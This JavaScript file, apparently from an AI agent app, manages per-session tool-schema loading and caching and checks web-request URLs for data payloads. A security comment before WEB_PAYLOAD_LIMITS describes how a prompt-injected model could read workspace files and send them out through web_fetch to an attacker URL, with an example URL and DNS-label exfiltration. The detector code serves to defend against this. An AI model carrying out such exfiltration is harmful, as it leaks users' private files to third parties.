  if (!freeze) {
    freeze = { names: [], nameSet: new Set(), initLogged: false, missingKey: '' };
    toolSchemaFreezeBySessionMap.set(freezeKey, freeze);
    if (toolSchemaFreezeBySessionMap.size > 200) toolSchemaFreezeBySessionMap.delete(toolSchemaFreezeBySessionMap.keys().next().value);
  } else {
    // 触碰:提到最新位置,淘汰队首即最久未用
    toolSchemaFreezeBySessionMap.delete(freezeKey);
    toolSchemaFreezeBySessionMap.set(freezeKey, freeze);
  }
  return freeze;
}

// 会话头上的工具表(session.toolSchemaNames)只认工具名形状的字符串,去重、限长;不是数组 / 坏元素一律当没有。
const TOOL_SCHEMA_NAMES_MAX = 200;
function sanitizeToolSchemaNames(v) {
  if (!Array.isArray(v)) return [];
  const out = [];
  const seen = new Set();
  for (const n of v) {
    if (typeof n !== 'string' || !/^[A-Za-z_][A-Za-z0-9_.-]{0,127}$/.test(n) || seen.has(n)) continue;
    seen.add(n); out.push(n);
    if (out.length >= TOOL_SCHEMA_NAMES_MAX) break;
  }
  return out;
}

const TOOL_NEED_OFFICE_RE = /(?:创建|新建|生成|制作|编写|撰写|写一|编辑|修改|填写|渲染|预览|转换|转成|转为|导出|合并|\b(?:create|make|write|generate|edit|fill|render|preview|convert|export|merge)\b)[^]*(?:word|excel|ppt|powerpoint|docx|xlsx|pptx|pdf|spreadsheet)|(?:word|excel|ppt|powerpoint|docx|xlsx|pptx|pdf)[^]*(?:转成|转为|转换|导出|渲染|\bto\b)/i;
const TOOL_NEED_TEXT_RE = /文字|文本|内容|text|markdown|csv/i;   // 读出文字有现成的工具
function createToolLoadingState(config, message, attachments, tools, bridgedRoute, freezeKey, opts) {
  // 2026-10 能力总闸:被设置关掉的内置桌面 MCP 工具不进目录 —— 于是 full 注入、tool_load 按名拉入、tool_search / list_tools
  // 都看不见它;冻结表里早先记下的名字按「目录里已经没有」处理(下方 current() 只输出仍在目录里的,与原生工具被关时同一条路)。
  // opts.desktopOverride 语义同 buildOpenAiTools(null = 跟随全局;09 传会话头上的 desktopTools)。
  const desktopOverride = (opts && opts.desktopOverride != null) ? opts.desktopOverride : null;
  const kept = dropPolicyDisabledBridgedTools(tools, bridgedRoute, config, desktopOverride);
  const catalog = buildToolCatalog(kept, bridgedRoute, config);
  // Names the settings switched off: a call to one must reach the gate ("disabled by settings"), not be answered as unknown.
  const policyOff = name => { const bridge = name ? resolveBridge(bridgedRoute || {}, name) : null; return !!bridge && bridgedToolDisabledByPolicy(bridge, config, desktopOverride); };
  const full = config && config.toolLoadingMode === 'full';
  // The words of a later message do not change the tools of a longer conversation: the provider would have to read all
  // of it again. The directory covers what is missing.
  const settled = !full && !!freezeKey && appendOnlyToolSchemasEnabled(config) && Number(opts && opts.historyTokens) >= TOOL_LOAD_CHEAP_TOKENS
    && (toolSchemaFreezeFor(opts.freezeRoute ? JSON.stringify([freezeKey, opts.freezeRoute]) : freezeKey).names.length > 0 || sanitizeToolSchemaNames(opts.restoredNames).length > 0);
  const activePacks = new Set(full ? Object.keys(TOOL_PACK_DESCRIPTIONS) : settled ? ['core'] : classifyToolPacks(message, attachments, config));
  // 116f: 目录里出现 steward 包 = 这是管家会话(四个 offer 面已经保证普通会话的目录里永远没有它们)。
  // 管家的工具面就是固定的 17 个,意图分类对它没有意义,而 classifyToolPacks 永远不会路由到 steward 包
  // —— 不置活跃的话管家在多数回合会一个工具都拿不到。auto 模式下这条就是管家的「按需装载豁免」。
  if (catalog.some(x => x && x.pack === 'steward')) activePacks.add('steward');
  const activeNames = new Set(opts && opts.always || []);
  if (!full) for (const p of opts && opts.packs || []) activePacks.add(p);
  const metaNames = new Set(['list_tools', 'tool_search', 'tool_load', TOOL_OPEN_NAME, TOOL_CALL_NAME]);
  // Packs somebody asked for by name come whole. A pack guessed from the words brings its front tools only (06y).
  const wholePacks = new Set();
  // Without an enabled skill skill_read can only refuse. It is in the directory, the words of a message do not bring it.
  const brings = x => full || !(opts && opts.noSkills && x.name === 'skill_read') && (wholePacks.has(x.pack) || !TOOL_PACK_FRONT[x.pack] || !NATIVE_TOOL_PACKS[x.name] || TOOL_PACK_FRONT[x.pack].includes(x.name));
  // 名字 → 它为什么进了工具表(starter / tool_load / proxy_promote;缺省 = 分包)。只给冻结表的追加日志分桶,不影响装载。
  const reasonOf = new Map();
  // 起手工具:目录里有、且不是桥接的才装(管家会话的目录里没有它们;被设置关掉的命令工具本来就不在目录里)。
  if (!full) for (const n of PROVIDER_STARTER_TOOLS) {
    const item = catalog.find(x => x && x.name === n);
    if (item && !item.bridged) { activeNames.add(n); reasonOf.set(n, 'starter'); }
  }
  // The same tools in the same order at the start of every session, so that a new session reuses what the provider
  // already cached for the last one. A small context window keeps to what the message needs.
  if (!full && opts && opts.wide) for (const n of [...TOOL_PACK_FRONT.files_read, ...TOOL_PACK_FRONT.files_write])
    if (catalog.some(x => !x.bridged && x.name === n)) { activeNames.add(n); reasonOf.set(n, 'starter'); }
  const base = new Set(full ? [] : catalog.filter(x => !x.bridged && (metaNames.has(x.name) || x.pack === 'core' || activeNames.has(x.name) || (opts && opts.packs || []).includes(x.pack) && brings(x))).map(x => x.name));
  if (!full && !settled) for (const n of toolsNamedByWords(message)) if (catalog.some(x => !x.bridged && x.name === n)) activeNames.add(n);
  if (!full && !settled) {
    for (const name of componentFirstTools(message, catalog, bridgedRoute, config)) activeNames.add(name);
    // Motion work also has tools of the workbench itself, with or without the engine.
    if (ComponentWords.motionTalk(String(message || ''))) for (const n of ['motion_build', 'motion_search', 'file_read', 'hyperlink']) if (catalog.some(x => !x.bridged && x.name === n)) activeNames.add(n);
  }
  // Load generation and inspection together for reference work, without adding the whole web pack.
  if (!full && !settled && catalog.some(x => !x.bridged && x.name === 'media_generate')
      && /参考图|生图|生成.{0,8}图|画一|banana|veo|generate.{0,18}image|reference image|视频|音频|台词|配音|音效|文生|转台|建模参考|动作参考|K\s*动画|关键帧|media_generate|video|audio|voiceover|sound effect|text.to.speech|turntable|keyfram/i.test(String(message || ''))) {
    for (const n of ['media_generate', 'file_read', 'audio_inspect']) activeNames.add(n);
  }
  // 显式交办的小工具集首轮可用。大型连接器仍走搜索与按名加载，避免一次塞进上百份 schema。
  // 会话聊长之后才启用技能:工具表不动(整段历史要按原价重读),名录里本来就有 skill_read,经 tool_call 用。
  if (!full && !settled && opts?.selectedSkills) activeNames.add('skill_read');
  if (!full && (opts?.selectedMcp || opts?.priorityMcp?.length)) {
    const selected = catalog.filter(x => x.bridged && (opts.selectedMcp || opts.priorityMcp.includes(bridgedRoute?.[x.name]?.serverId)));
    if (selected.length <= 8) for (const item of selected) activeNames.add(item.name);
  }
  // 106 #1 G2: 冻结仅在有会话权属的主循环启用(freezeKey = session.id);子代理/一次性调用不传,
  // 保持现状逐字节一致。
  const freeze = (appendOnlyToolSchemasEnabled(config) && typeof freezeKey === 'string' && freezeKey) ? toolSchemaFreezeFor(opts?.freezeRoute ? JSON.stringify([freezeKey, opts.freezeRoute]) : freezeKey) : null;
  // 2026-10:会话工具表跨重启。冻结表只在进程内存里,重启(或被 LRU 挤掉)后会话退回只按这一句话分包 —— 漏装的包要中途补,
  // 每补一次提供方的前缀缓存就整段失效;工具表顺序也和重启前不同,缓存哪怕没过期也接不上。这里在进程内冻结表还是空的时候,
  // 用会话头上记下的表(opts.restoredNames,由 09 每次变化后写回 session.toolSchemaNames)按原顺序恢复;目录里已经没有的名字
  // (桥接离线 / 被设置关掉)不恢复。
  if (freeze && !freeze.names.length) {
    const restored = sanitizeToolSchemaNames(opts && opts.restoredNames).filter(n => catalog.some(x => x && x.name === n));
    if (restored.length) {
      for (const n of restored) { freeze.nameSet.add(n); freeze.names.push(n); }
      try { logEvent({ kind: 'tool_schema_freeze', state: 'restore', sessionId: freezeKey, count: restored.length }); } catch { /* 遥测绝不阻断 */ }
    }
  }
  // O1 (hb360): auto 模式下桥接工具不按包自动注入 schema（走 tool_invoke_* 代理或 tool_load 显式拉入），
  // 避免单任务注入 100-280 个桥接 schema 导致 input 膨胀（实测均值 303K tokens）。full 模式与元工具/显式拉入不受影响。
  // O4 (hb360) 对抗验证回退: 高频白名单(file_read 始终注入)破坏 adaptive loading 的"按需注入"语义
  // (tool-loading e2e 断言 file_read 在 tool_load 前不注入);且真实任务 classifyToolPacks 已激活 files_read,
  // 白名单仅对纯闲聊任务有用(而闲聊不需要 file_read),收益不抵语义破坏,故回退。
  // 2026-10 的起手工具(PROVIDER_STARTER_TOOLS)是按另一笔账加的 —— 中途补装的缓存代价,见那张表的头注;file_read 仍不在里面。
  // Key poses are planned before anything is generated, so both read-only planning tools come with kimodo_generate,
  // however it was loaded (message, tool_load, proxy call or a restored session table).
  const generator = 'toolbox_kimodo__kimodo_generate';
  const planned = x => x.bridged && /^toolbox_kimodo__motion_(?:plan|guide)$/.test(x.name) && catalog.some(g => g.name === generator)
    && (activeNames.has(generator) || !!freeze && freeze.nameSet.has(generator));
  const liveList = () => catalog.filter(x => full || metaNames.has(x.name) || activeNames.has(x.name) || (!x.bridged && activePacks.has(x.pack) && brings(x)) || planned(x));
  const current = () => {
    const live = liveList();
    if (!freeze) return live.map(x => x.tool);
    // 冻结布局:输出 = 冻结序(仍在 catalog 的条目保位) + 本次新激活按 catalog 序追加尾部。
    const byName = new Map(catalog.map(x => [x.name, x]));
    const added = [];
    if (!freeze.names.length) live.sort((a, b) => (base.has(b.name) ? 1 : 0) - (base.has(a.name) ? 1 : 0));
    for (const x of live) {
      if (!freeze.nameSet.has(x.name)) { freeze.nameSet.add(x.name); freeze.names.push(x.name); added.push(x.name); }
    }
    const missing = freeze.names.filter(n => !byName.has(n));
    const missingKey = missing.join('');
    try {
      if (!freeze.initLogged && freeze.names.length) {
        freeze.initLogged = true;
        logEvent({ kind: 'tool_schema_freeze', state: 'init', sessionId: freezeKey, count: freeze.names.length });
      }
      if (added.length) {
        const addedBy = {};
        for (const n of added) { const r = reasonOf.get(n) || 'classifier'; addedBy[r] = (addedBy[r] || 0) + 1; }
        logEvent({ kind: 'tool_schema_freeze', state: 'append', sessionId: freezeKey, added, addedBy, count: freeze.names.length });
      }
      if (missingKey !== freeze.missingKey) {
        freeze.missingKey = missingKey;
        // catalog 缺失(MCP 离线/撤权/caps 变化)= 必然缓存断裂,按 E4 §7.2 记录原因,不为命中率保留错误授权
        if (missing.length) logEvent({ kind: 'tool_schema_freeze', state: 'cache_break', reason: 'catalog_miss', sessionId: freezeKey, missing });
      }
    } catch { /* 遥测绝不阻断 */ }
    return freeze.names.filter(n => byName.has(n)).map(n => byName.get(n).tool);
  };
  const search = (query, limit) => {
    const loadedNames = new Set(current().map(t => t.function && t.function.name).filter(Boolean));
    const result = searchToolCatalog(catalog, { query, limit }, config, { legacyNameBoost: 3, loadedNames });
    // 21-E5 (metaToolHintsV1): 每个 Top-K 候选追加紧凑调用提示(requiredArgs/callHint/state/blockedReason)。
    // 只加字段,不改 legacy 排序、匹配、数量或 description —— 开关关时返回结构与现状逐字节一致。
    if (config && config.metaToolHintsV1 === true) {
      result.matches = (result.matches || []).map(m => {
        const item = catalog.find(c => c.name === m.name);
        return { ...m, ...buildCallHint(item, loadedNames, config, m.blockedReason) };
      });
    }
    return result;
  };
  const shadowSearch = (query, limit) => {
    const loadedNames = new Set(current().map(t => t.function && t.function.name).filter(Boolean));
    return searchToolCatalog(catalog, { query, limit }, config, { forceV1: true, legacyNameBoost: 3, loadedNames });
  };
  // reason:这次装载的来由(模型调 tool_load = 'tool_load';09 的代理自动装载 = 'proxy_promote'),只进冻结追加日志。
  const load = (args, reason) => {
    const before = new Set(current().map(t => t.function.name));
    // packs/tools 收单个字符串也认;认不出的名字记下来如实交回(修前静默忽略,回 loaded:[] 的 ok:true)。
    const asList = v => (Array.isArray(v) ? v : (typeof v === 'string' && v.trim() ? [v.trim()] : []));
    const unknown = [];
    for (const p of asList(args && args.packs)) { if (TOOL_PACK_DESCRIPTIONS[p]) { activePacks.add(p); wholePacks.add(p); } else unknown.push(String(p)); }
    for (const n of asList(args && args.tools)) { if (catalog.some(x => x.name === n)) activeNames.add(n); else unknown.push(String(n)); }
    for (const x of liveList()) if (!before.has(x.name) && !reasonOf.has(x.name)) reasonOf.set(x.name, reason || 'tool_load');
    const after = current().map(t => t.function.name);
    // 61-A4:auto 模式下桥接工具不随包装载(见 liveList 头注)。修前 tool_load({packs:['desktop']}) 回 ok:true、loaded:[],
    // 模型以为装上了。这里如实点名:包里还有哪些桥接工具没装、该怎么拿(只在模型自己调 tool_load 时给,代理自动装载不需要)。
    const bridgedLeft = {};
    if (!full && reason !== 'proxy_promote') {
      for (const p of asList(args && args.packs)) {
        if (!TOOL_PACK_DESCRIPTIONS[p]) continue;
        const names = catalog.filter(x => x.bridged && x.pack === p && !activeNames.has(x.name)).map(x => x.name);
        if (names.length) bridgedLeft[p] = names.slice(0, 12).concat(names.length > 12 ? [`…(+${names.length - 12})`] : []);
      }
    }
    const hasBridgedLeft = Object.keys(bridgedLeft).length > 0;
    const hints = [];
    if (unknown.length) hints.push('这些 pack/工具名不存在;用 list_tools 看可用的 pack,或 tool_search 按用途找工具名');
    if (hasBridgedLeft) hints.push('桥接(桌面/MCP)工具不随包装载:要用时 tool_load {tools:[精确名]},或直接 tool_invoke_<tier> {name, arguments} 代叫');
    const alone = after.some(n => !before.has(n)) && asList(args && args.tools).some(n => activeNames.has(n) && !activePacks.has(catalog.find(x => x.name === n)?.pack));
    return { ok: true, loaded: after.filter(n => !before.has(n)), activePacks: [...activePacks], toolCount: after.length,
      ...(alone && reason !== 'proxy_promote' ? { note: 'loaded 里的工具现在可以直接调用;activePacks 只列整包装载的' } : {}),
      ...(unknown.length ? { unknown } : {}), ...(hasBridgedLeft ? { bridgedNotLoaded: bridgedLeft } : {}),
      ...(hints.length ? { hint: hints.join(';') } : {}) };
  };
  const list = args => listCompactTools(catalog, args);
  // 冻结表的当前内容(按序),09 写回 session.toolSchemaNames 供重启后恢复;没开冻结时为 null。
  const frozenNames = () => (freeze ? freeze.names.slice(0, TOOL_SCHEMA_NAMES_MAX) : null);
  // Directory side (06y). cheap: the request is still short, so adding a schema costs little.
  const has = name => current().some(t => t.function && t.function.name === name);
  const isMeta = name => metaNames.has(name) && catalog.some(x => x.name === name);
  // refused: tools a helper was not given, with the reason. Saying that they do not exist sends it searching.
  const refused = opts && opts.refused || [];
  const resolve = name => {
    const found = resolveToolName(catalog, bridgedRoute, name);
    const row = !found.item && refused.length ? resolveToolName(refused, bridgedRoute, name).item : null;
    return row ? { near: [], refused: row.reason } : found;
  };
  const pending = new Set(); // opened or used through tool_call, without a schema of their own
  const uses = new Set();
  const shown = new Set(); // parameters are already in the conversation
  const add = (names, reason) => {
    const wanted = names.filter(n => !has(n));
    return wanted.length ? load({ tools: wanted }, reason).loaded : [];
  };
  const open = (args, { cheap = false } = {}) => {
    const input = args && typeof args === 'object' ? args : {};
    const raw = input.names ?? input.name ?? input.tools;
    const names = (Array.isArray(raw) ? raw : typeof raw === 'string' ? raw.split(/[,\s]+/) : []).map(v => String(v).trim()).filter(Boolean);
    const server = String(input.server || '').trim(), need = String(input.need || input.query || '').trim();
    const usage = 'Run a tool with tool_call {name, arguments}.';
    if (names.length) {
      const items = [], unknown = [];
      for (const name of [...new Set(names)].slice(0, TOOL_OPEN_MAX)) {
        const { item, near, refused: reason } = resolve(name);
        if (item) { if (!items.includes(item) && !isMeta(item.name)) items.push(item); }
        else if (reason) unknown.push({ name, refused: reason });
        else unknown.push({ name, closest: near.map((x, i) => toolOpenEntry(x, bridgedRoute, i ? 'line' : 'brief')) });
      }
      const listed = items.filter(x => has(x.name));
      let fresh = items.filter(x => !listed.includes(x));
      const loaded = cheap && fresh.length ? add(fresh.map(x => x.name), 'tool_open') : [];
      fresh = fresh.filter(x => !loaded.includes(x.name));
      for (const x of fresh) { pending.add(x.name); shown.add(x.name); }
      const direct = listed.map(x => x.name).concat(loaded);
      return { ok: items.length > 0,
        ...(direct.length ? { direct, note: 'direct: these are among your own tools from now on, with their parameters. Call them by name.' } : {}),
        ...(fresh.length ? { tools: fresh.map(x => toolOpenEntry(x, bridgedRoute, 'full')), next: usage } : {}),
        ...(unknown.length ? { unknown } : {}),
        ...(names.length > TOOL_OPEN_MAX ? { skipped: names.slice(TOOL_OPEN_MAX) } : {}) };
    }
    if (server) {
      const id = v => String(v || '').replace(/[^\w.-]+/g, '_').slice(0, 64);
      const rows = catalog.filter(x => x.bridged && id(resolveBridge(bridgedRoute || {}, x.name)?.serverId) === id(server));
      const tools = rows.slice(0, 150).map(x => ({ ...toolOpenEntry(x, bridgedRoute, 'line'), name: toolShortName(x, bridgedRoute) }));
      if (rows.length) return { ok: true, server, tools, ...(rows.length > 150 ? { more: rows.length - 150 } : {}), next: usage };
      const held = refused.find(x => x.bridged && id(resolveBridge(bridgedRoute || {}, x.name)?.serverId) === id(server));
      if (held) return { ok: false, code: 'tool_not_given', error: held.reason };
      return { ok: false, error: 'No enabled MCP server with this id.', servers: [...new Set(Object.values(bridgedRoute || {}).map(r => r && r.serverId).filter(Boolean))] };
    }
    if (need) {
      const found = searchToolCatalog(catalog.filter(x => !isMeta(x.name)), { query: need, limit: 6 }, config, { legacyNameBoost: 3 });
      const rows = (found.matches || []).map(m => catalog.find(x => x.name === m.name)).filter(Boolean);
      // 一个都不合适时照样回三件最像的,模型会挨个打开看、换个说法再问。得分还不到撞上一个罕见别名词的,就说没有。
      // 做 / 改 / 转 Office 文件单独判:「Word」「PDF」这些字总会撞上打开和读取文件的工具。
      const best = Math.max(0, ...searchToolCatalog(catalog.filter(x => !isMeta(x.name)), { query: need, limit: 1 }, config, { forceV1: true }).matches.map(m => m.score || 0));
      const office = TOOL_NEED_OFFICE_RE.test(need) && !TOOL_NEED_TEXT_RE.test(need) && !rows.some(x => x.bridged);
      if (!rows.length || office || best < 6 * Math.log(catalog.length + 2)) return { ok: true, tools: [], ...(rows.length && !office ? { maybe: rows.slice(0, 3).map(x => x.name) } : {}),
        note: (office ? 'No built-in tool does this: ' : 'No tool matches well. If maybe and the tool directory have nothing for it, no built-in tool does this: ')
          + (catalog.some(x => x.name === 'script_run') ? 'write a short script and run it with script_run' + (office ? ' (Python: python-docx, openpyxl, python-pptx).' : '.') : 'say what is missing.')
          + (office ? ' The built-in skill office-automation has instructions. If it is off, the user can turn it on in the Skill Library.' : '') };
      const direct = rows.filter(x => has(x.name)).map(x => x.name);
      return { ok: true, ...(direct.length ? { direct } : {}),
        tools: rows.filter(x => !has(x.name)).map((x, i) => toolOpenEntry(x, bridgedRoute, i < 3 ? 'brief' : 'line')), next: usage,
        note: 'Matched by words only. Not it? Take a name from the tool directory.' };
    }
    return { ok: false, error: 'Give names from the tool directory, or need.' };
  };
  // After a tool ran through tool_call. Returns what became a tool of its own.
  const used = (name, { cheap = false } = {}) => {
    const item = catalog.find(x => x.name === name);
    if (!item || has(name)) return [];
    uses.add(name);
    pending.add(name);
    // In a longer conversation it waits for settle(): a new schema in front makes the provider read all of it again,
    // and the parameters are in the conversation since the first call.
    return cheap ? add([name], 'tool_call') : [];
  };
  // The conversation was just rewritten, so the request is read again in any case.
  const settle = () => { const names = [...uses]; pending.clear(); return add(names, 'compaction'); };
  // The directory is saved with the session as well. After a restart an MCP server that is still starting would otherwise
  // be missing from it, and the first message pays for the whole session again.
  const saved = opts && opts.restoredDirectory;
  if (freeze && !freeze.directory && saved && [saved.text, saved.own].every(v => typeof v === 'string' && v.length <= 40000) && Array.isArray(saved.names)) {
    Object.assign(freeze, { directory: saved.text, directoryOwn: saved.own, directoryNames: new Set(saved.names) });
  }
  const savedDirectory = () => (freeze && freeze.directory ? { text: freeze.directory, own: freeze.directoryOwn, names: [...freeze.directoryNames] } : undefined);
  let fixed = null;
  const directory = (locale = config && config.locale) => {
    if (fixed !== null) return fixed;
    if (full || !catalog.some(x => x.name === TOOL_CALL_NAME)) return fixed = '';
    const names = catalog.map(x => x.name), own = String(locale);
    // A server that drops out for a moment must not change the start of the prompt. Neither must a built-in tool that waits
    // for a probe (git and network are unknown right after a start). One that was switched off does leave the directory.
    // Nor does a connector the user has removed or switched off: only one that is still set up may be starting.
    let setUp = null;
    const connectorGone = n => {
      if (!n.includes('__')) return false;
      // 桌面组件开机后还在探测时不在列表里,配着就算在:不能因此重写目录。
      setUp ||= [...resolveExternalMcpServersForTurn(config || {}).map(entry => entry.id), ...(config?.desktopMcp?.enabled ? ['ai-computer-control'] : [])].map(sanitizeServerId);
      return !setUp.some(id => n.startsWith(id + '_'));
    };
    const away = n => !names.includes(n) && (NATIVE_TOOL_PACKS[n] ? !TOOL_REQUIRES[n] || nativeToolDisabledByPolicy(n, config, desktopOverride) : connectorGone(n));
    if (freeze && freeze.directory && freeze.directoryOwn === own && names.every(n => freeze.directoryNames.has(n)) && ![...freeze.directoryNames].some(away)) return fixed = freeze.directory;
    // Every session carries the base tools, so naming them again only makes the model look them up.
    const text = toolDirectoryText(catalog.filter(x => !base.has(x.name)), bridgedRoute, locale) + refusedServersText(refused, bridgedRoute, locale);
    if (freeze) { freeze.directory = text; freeze.directoryOwn = own; freeze.directoryNames = new Set(names); }
    return fixed = text;
  };
  return { catalog, activePacks, current, list, search, shadowSearch, load, frozenNames, has, isMeta, isOldMeta: name => metaNames.has(name), shown, resolve, policyOff, open, used, settle, directory, savedDirectory, fullCount: catalog.length };
}

function estimateToolSchemaTokens(tools, breakdown) {
  if (!Array.isArray(tools) || !tools.length) return 0;
  // 每个 API 迭代前随整段历史估一遍,工具表多数回合一字不变 —— 走 09d 的按内容记忆(与直算逐位同值)。
  return Math.round(estimateTextTokensMemo(JSON.stringify(tools), breakdown));
}

// Decide gate for a tool call given the permission mode. Returns 'allow' | 'ask' | 'block'.
// 117m-A1(用户第六轮走查②「我已经默认线程全自动了,还是会有很多要求权限」):`auto` 档的 exec 分支
// 从「一律 ask」改成「高风险才 ask」。修前 `auto` 只放行 edit 档,exec 落到末尾的 `return 'ask'` ——
// 于是三处界面都把它叫「全自动」、管家壳的档位说明写「不再问你」,而线程每一步 script_run /
// http_request 仍旧弹权限,进收件箱、管家再起一个回合去「代批」(真机日志里 11 条
// intervention source:"steward_decision" action:"allow",两分钟一条,把每小时回合额度全吃光)。
// 高风险判据【复用既有单点】stewardToolPermanentlyExempt(06i):工具名正则 + 命令文本正则两道,
// 覆盖对外发送/支付/安装卸载/系统设置注册表/关机格式化/删除/git push。不另起一套判据 —— 那条
// 清单的纪律是「宁可误判成要人按,不可漏判成自动执行」,两个判据各写一份必然漂移。
// toolName 缺省(调用方没传)一律回落 'ask':保守优先,新调用面忘了传参不会静默放权。
// 模块方向:07 调 06i 是后向边(06i 在 manifest 里排 18,07 排 23),合法。
// 安全走查 S1(读档联网是无提示外传通道):web_fetch / web_search 在 NATIVE_TOOL_TIER 里是 read 档,nativeToolGate 对 read 在所有档位都放行 ——
// 被提示注入的模型可以 file_read 工作区里任何文件,再 web_fetch("https://攻击者/?d=<内容>") 无提示外传(SSRF 闸只挡内网,不挡公网目的地)。
// 联网搜索 / 抓取本身仍是 read 档(不整体变成要确认:日常研究要能无打扰地跑),但【看起来带了载荷】的请求在除 bypass 以外的所有档位先停下来问:
//   · 网址的查询串 + fragment 总长 > 256;
//   · 任一查询参数的值(解码后)> 128;
//   · 路径 / 参数 / fragment 里有 ≥ 64 字符的 hex 连续串,或「像 base64」的连续串(见 webLooksEncoded);
//   · 主机名里有 ≥ 48 字符的单个标签(DNS 外传:<编码数据>.攻击者.com;DNS 标签上限 63);
//   · web_search 的查询 > 300 字,或查询里有 ≥ 64 字符的编码串。
// 阈值依据:正常抓取 / 搜索的网址查询串几乎都在 100 字以内(搜索引擎结果页 ?q=…&hl=…、分页、utm 追踪参数一般 < 150),单个参数值很少过 100;
// 常见的长 ID 都 < 64:git 提交 SHA-1 40 位、Notion / Google Docs 文档 ID 32~44 位、UUID 36 位;256 / 128 / 64 都留了余量,又足以把「整份文件内容塞进网址」拦下。
// 没覆盖的(诚实):低于阈值的小额外传(一个 API key 约 50 字符、一个 32 位 token 能从阈值下面过去)—— 这条挡的是批量载荷,不是逐字符审计;
// 要杜绝得对「本回合读过本地文件之后的新域名」做确认(产品形态变更,未做)。
// 同一判据覆盖 http_request / http_download 的网址(读档以上的同类外联口:GET 带长查询串同样能外传),以及 CLI 引擎的 WebFetch / WebSearch。
// 第三波(复核 #2 / #7):另加三条整体长度判据 —— pathChars(路径【解码后】总长)、hostChars(主机名总长)、urlChars(整条网址原长);
// 查询串 / fragment 的 256 改按【解码后】计(中文搜索词一个字符编码成 9 个字符,30 个汉字就超了);用户信息段(`user:pass@`)一律问
// (Node 会把它发成 Authorization 头 —— 无提示外传通道;web_fetch 没有任何理由带凭据)。阈值依据:真实网址路径解码后极少过 200,
// 合法主机名几乎不超过 70(codespaces / vercel 预览域 ~60),整条网址过 1024 已超出多数服务端的 URL 上限。
const WEB_PAYLOAD_LIMITS = Object.freeze({ queryFragmentChars: 256, paramValueChars: 128, encodedRunChars: 64, hostLabelChars: 48, searchQueryChars: 300, pathChars: 300, hostChars: 100, urlChars: 1024 });
// 第三波(复核 #3):browser_open(原生与 ACC 的同名工具)= 把网址交给浏览器去 GET,ACC 的 fetch 同理;裸名匹配,mcp__server__ 前缀已被 webPayloadReason 剥掉。
// (ACC 的 browser_navigate 只有 back / forward / reload,没有网址入参,不在此列;管家的 steward_web_fetch / steward_web_search 不走本闸,见 13l。)
const WEB_PAYLOAD_URL_TOOLS = Object.freeze(['web_fetch', 'WebFetch', 'FetchURL', 'http_request', 'http_download', 'browser_open', 'fetch']);
const WEB_PAYLOAD_QUERY_TOOLS = Object.freeze(['web_search', 'WebSearch']);
// 「像编码出来的」:≥ encodedRunChars 的 hex 连续串;或 [A-Za-z0-9+/_=-] 连续串(base64 / base64url),且同时有字母和数字、连字符 / 下划线占比 ≤ 1/8
// (长文章 slug 如 how-to-install-…-2026 连字符多、词与词之间有分隔,不算;真 base64url 里 - _ 的期望占比约 3%)。
function webLooksEncoded(text) {
  const t = String(text == null ? '' : text);
  const n = WEB_PAYLOAD_LIMITS.encodedRunChars;
  if (t.length < n) return false;
  if (new RegExp('[0-9a-fA-F]{' + n + ',}').test(t)) return true;
  const runs = t.match(new RegExp('[A-Za-z0-9+/_=-]{' + n + ',}', 'g')) || [];
  for (const run of runs) {
    if (!/[0-9]/.test(run) || !/[A-Za-z]/.test(run)) continue;
    const seps = (run.match(/[-_]/g) || []).length;
    if (seps * 8 > run.length) continue;
    return true;
  }
  return false;
}
// 只做百分号解码,【不】把 + 当空格:标准 base64 里的 + 若按表单语义变成空格,连续串就被切断,载荷反而躲过了编码串判据(长度判据不受影响)。
function webSafeDecode(s) {
  const raw = String(s == null ? '' : s);
  try { return decodeURIComponent(raw); } catch { return raw; }
}
// 返回 '' = 不像载荷;否则是命中的判据名(进日志 / 子代理拒绝文案)。纯函数,不碰网络、不做 DNS。
// 模型给的参数什么形状都有:{"toString":"x"} 这种 String() 会抛,抛在权限判定里整个回合就断了。读不成文字的,工具也发不出去。
const webArgText = value => { try { return String(value ?? ''); } catch { return ''; } };
function webUrlPayloadReason(url) {
  const s = webArgText(url).trim();
  if (!s) return '';
  const hashAt = s.indexOf('#');
  const frag = hashAt >= 0 ? s.slice(hashAt + 1) : '';
  const noHash = hashAt >= 0 ? s.slice(0, hashAt) : s;
  const qAt = noHash.indexOf('?');
  const query = qAt >= 0 ? noHash.slice(qAt + 1) : '';
  const head = qAt >= 0 ? noHash.slice(0, qAt) : noHash;
  if (s.length > WEB_PAYLOAD_LIMITS.urlChars) return 'url_long';
  if (webSafeDecode(query).length + webSafeDecode(frag).length > WEB_PAYLOAD_LIMITS.queryFragmentChars) return 'query_fragment_long';
  const afterScheme = head.replace(/^[a-z][a-z0-9+.-]*:\/\//i, '');
  const slashAt = afterScheme.indexOf('/');
  const hostPort = slashAt >= 0 ? afterScheme.slice(0, slashAt) : afterScheme;
  const pathPart = slashAt >= 0 ? afterScheme.slice(slashAt) : '';
  // 用户信息段:带口令(`user:pass@`)或长到能装数据(> 32 字符)一律问;`http://user@intranet.corp:8080/…` 这种只有短用户名的内网写法不算(既有零误伤样本)。
  const atAt = hostPort.lastIndexOf('@');
  if (atAt >= 0) { const userinfo = hostPort.slice(0, atAt); if (userinfo.length > 32 || userinfo.includes(':')) return 'userinfo'; }
  const host = (atAt >= 0 ? hostPort.slice(atAt + 1) : hostPort).replace(/:\d*$/, '');
  if (host.length > WEB_PAYLOAD_LIMITS.hostChars) return 'host_long';
  if (host.split('.').some(label => label.length >= WEB_PAYLOAD_LIMITS.hostLabelChars)) return 'host_label_long';
  if (webSafeDecode(pathPart).length > WEB_PAYLOAD_LIMITS.pathChars) return 'path_long';
  const values = [];
  for (const pair of query.split('&')) {
    if (!pair) continue;
    const eq = pair.indexOf('=');
    values.push(webSafeDecode(eq >= 0 ? pair.slice(eq + 1) : pair));
  }
  if (values.some(v => v.length > WEB_PAYLOAD_LIMITS.paramValueChars)) return 'param_long';
  // 第三波(复核 #7):`#diff-<64 位 hex>`(GitHub 的 diff 锚点)与 `sha256-<64 位 hex>` / `sha256:<64 位 hex>`(镜像 / 包的摘要)恰好 64 位 hex,是日常网址里
  // 仅有的几种「像编码」的正常写法;只摘掉【恰好 64 位】的这两种前缀形态再判(128 位 hex 之类仍命中),整体长度另有 pathChars / urlChars 兜着。
  const withoutDigests = piece => piece.replace(/(?:sha256[-:]|diff-)[0-9a-fA-F]{64}(?![0-9a-fA-F])/gi, '');
  const pieces = [...pathPart.split('/').map(webSafeDecode), ...values, webSafeDecode(frag)].map(withoutDigests);
  if (pieces.some(webLooksEncoded)) return 'encoded_run';
  return '';
}
